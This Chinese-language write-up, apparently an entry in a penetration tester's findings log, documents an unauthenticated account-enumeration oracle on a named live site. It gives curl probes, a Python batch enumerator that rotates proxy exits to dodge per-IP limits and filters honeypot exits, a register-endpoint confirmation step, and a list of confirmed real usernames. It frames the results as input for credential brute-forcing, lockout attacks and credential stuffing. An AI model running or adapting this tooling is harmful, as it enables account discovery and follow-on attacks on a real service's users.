# bghz.cc /api/captcha/enabled 免鉴权账号存在性 oracle

## 1. 结论与判据（先看这段再用）

接口：`GET https://www.bghz.cc/api/captcha/enabled?username=<候选>`
鉴权：无。需要 Cookie/Token 之外的东西一概不要，带 `Origin: https://www.bghz.cc` + `Referer: https://www.bghz.cc/` + 浏览器 UA 即可。

响应恒为 HTTP 200 + 统一 JSON：

```json
{"code":200,"msg":"success","data":{"enabled":true}}
{"code":200,"msg":"success","data":{"enabled":false}}
```

`data.enabled` 的语义是「该 username 当前是否需要验证码」，实测是三态压缩成布尔：

| 候选名状态 | enabled | 能否下结论 |
|---|---|---|
| 已注册 | true | 存在（高置信） |
| 从未出现过的随机名 | false | **确定不存在**（单边硬判据） |
| 存在但已被打进 428 滑块锁 | true | 不能区分「存在」与「只是被锁」 |
| 不存在但被 6 次错口令打进锁定 | true | 假阳性来源 |

所以用法是：**false 直接判不存在；true 再用 register 文案去噪**：

- `POST /api/auth/register` `{"username":X,"password":"Zz9!aQ7x#2026","cardKey":"0000000000000000"}`
  - `{"code":400,"msg":"该账号已被注册"}` → 存在
  - `{"code":400,"msg":"兑换凭证不存在，请检查后重试"}` → 不存在（锁定态时也会回这句）
  - `账号需为 3-20 位字母、数字、下划线或连字符` → 名字格式非法，换名

## 2. 复现步骤

### 2.1 单发（阳性 + 阴性对照必须成对打）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
T=https://www.bghz.cc
# 阳性：已知真实账号
curl -sk -A "$UA" -H "Origin: $T" -H "Referer: $T/" "$T/api/captcha/enabled?username=admin"
# {"code":200,"msg":"success","data":{"enabled":true}}

# 阴性：现场生成的随机名
N="zzq$(head -c8 /dev/urandom | xxd -p)"
curl -sk -A "$UA" -H "Origin: $T" -H "Referer: $T/" "$T/api/captcha/enabled?username=$N"
# {"code":200,"msg":"success","data":{"enabled":false}}

# 去噪：对阳性名做 register 交叉确认
curl -sk -A "$UA" -X POST "$T/api/auth/register" \
  -H 'Content-Type: application/json' -H "Origin: $T" -H "Referer: $T/" \
  -d '{"username":"admin","password":"Zz9!aQ7x#2026","cardKey":"0000000000000000"}'
# {"code":400,"msg":"该账号已被注册","data":null}
```

### 2.2 批量脚本（出口池轮换 + 假出口过滤）

```python
#!/usr/bin/env python3
# bghz_captcha_enabled_oracle.py names.txt
# names.txt 每行一个候选用户名
import sys,json,ssl,time,urllib.request,urllib.error,urllib.parse
BASE="https://www.bghz.cc"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
PROXIES=json.load(open("exits.json"))            # ["http://ip:port", ...] 真后端出口
def is_real(b):
    return not ("REMOTE_ADDR =" in b or "REQUEST_URI =" in b)  # 假出口会回调试页
def get(path,px,tries=4,timeout=9):
    for _ in range(tries):
        op=urllib.request.build_opener(urllib.request.ProxyHandler({"http":px,"https":px}),
                                       urllib.request.HTTPSHandler(context=CTX))
        r=urllib.request.Request(BASE+path,headers={"User-Agent":UA,"Origin":BASE,"Referer":BASE+"/","Connection":"close"})
        try:
            with op.open(r,timeout=timeout) as resp:
                b=resp.read().decode("utf-8","replace")
                if is_real(b) and b.startswith("{"): return resp.status,b
        except urllib.error.HTTPError as e:
            b=e.read().decode("utf-8","replace")
            if is_real(b) and b.startswith("{"): return e.code,b
        except Exception: pass
        time.sleep(0.4)
    return 0,""
def enabled(u,px):
    s,b=get("/api/captcha/enabled?username="+urllib.parse.quote(u),px)
    try: return json.loads(b)["data"]["enabled"],b
    except Exception: return None,b
names=[l.strip() for l in open(sys.argv[1]) if l.strip()]
for i,u in enumerate(names):
    px=PROXIES[i%len(PROXIES)]
    en,b=enabled(u,px)
    print(json.dumps({"user":u,"enabled":en,"raw":b[:120],"exit":px},ensure_ascii=False))
    time.sleep(0.5)
```

判读：`enabled is False` → 不存在（可直接落报告）；`enabled is True` → 候选，用 2.1 的 register 调用逐条确认。

### 2.3 归一化行为（可以用来压缩字典）

服务端在查库前对 username 做 trim + 大小写归一：

```
ADMIN        -> true
" admin"     -> true
"admin "     -> true
adm / admi   -> false
```

含义：大小写/首尾空格变体不能用来绕过锁定计数或扩字典，枚举时统一小写一次即可。

### 2.4 无频控验证（这条通道不吃 register 配额）

固定一个出口对 `username=admin` 连打 25 发：业务侧返回 11 次 200 enabled=true，其余为出口超时无响应（len=0），**零 429、零 428、零账号锁**。register 侧是 10 次/60s 的写桶，本接口不是。两条通道可以交替用：先用本接口全量粗筛（免费），只对 true 的候选花 register 配额做确认。

## 3. 实测回显（2026-11-16，finding#219）

```
已知真实账号 9/9：
admin super daili tianyu xiaowu maomao xiaoxiao user001 10086
-> {"code":200,"msg":"success","data":{"enabled":true}}
（maomao 首测出口超时，补测 3/3 true）

随机不存在 12/12：
zzq57062551c3 zzqd32a87e753 zzq04c685dbb3 zzqf0f377c133 zzq7a119e78f6 zzq56f6299287
zzq525dcontrol9240 zzqe30cecontrolc5c zzqc9ac6e15d0 zzq8882925cef zzq07d691e3d2 zzq16f3e8936e
-> {"code":200,"msg":"success","data":{"enabled":false}}

register 互证：
admin   -> {"code":400,"msg":"该账号已被注册"}
10086   -> {"code":400,"msg":"该账号已被注册"}
xiaowu  -> {"code":400,"msg":"该账号已被注册"}
zzqnegdfe401 / zzqneg6dd0ed -> {"code":400,"msg":"兑换凭证不存在，请检查后重试"}
```

## 4. 与既有结论的关系（重要，别把语义搞混）

- **id=650**（未鉴权锁定 DoS）正文里断言「该接口对随机不存在用户名同样返回 true，所以是锁定态 oracle，不是存在性 oracle」。该结论只在**名字已被打入锁定态**时成立；对从未被攻击过的随机名，实测稳定返回 false。本条补齐了这一点：`false → 确定不存在`；`true → 存在 或 锁定`。锁定态噪声用 register 去噪。
- **id=644**（register 用户名存在性 oracle）：走写接口、消耗 10/60s 配额、且每个候选名会真的尝试写库。本条是读接口、零写、零配额，适合全量粗筛。
- **id=662 / 643 / 660**（captcha 校验逻辑 / 滑块 / OCR）：解决的是「拿到验证码后继续爆破」，本条解决的是「先决定打谁」。

## 5. 失败时的常见原因（排错）

1. **全部返回 `{"code":404,"msg":"接口不存在"}`（38B）**：出口落到了未登记/降级实例（或 veilx-edge 的 AUTH_ONLY 假面）。换出口，先用 `/api/health` 校验返回里有 `"db":"up"` 再发业务请求。
2. **返回 `REMOTE_ADDR = ... / REQUEST_URI = ...` 的纯文本**：代理是假出口/蜜罐回显页，直接丢弃该响应并换出口；脚本里必须按响应体过滤，不能只看 HTTP 200。
3. **所有请求 timeout / len=0**：出口被目标拉黑或代理已死；一次任务里 33 个出口通常只剩十几个能用，随时重测。
4. **true 但对 register 报「兑换凭证不存在」**：该名已被之前的爆破打进锁定态，属预期假阳性；换一个新随机名重做阴性对照，或等锁过期（实测 ≥180s）。
5. **中文/带点号用户名返回格式错误**：注册规则限定 3-20 位 `[A-Za-z0-9_-]`，这类名字不参与枚举。
6. **requests 走了本机 ALL_PROXY**：`Session.trust_env=False`，否则出口恒为本机共用出口，per-IP 限流判断全错。

## 6. 影响面

免鉴权、零成本、零写桶的全站账号存在性判断，可直接产出「真实账号清单」喂给：凭据强度验证（配合 id=660 的 OCR 图形码链）、账号级锁定打击（id=650）、以及社工/撞库前置画像。额外泄露每个账号当前是否处于被要求验证码的状态，可用于判断该账号近期是否正被他人攻击。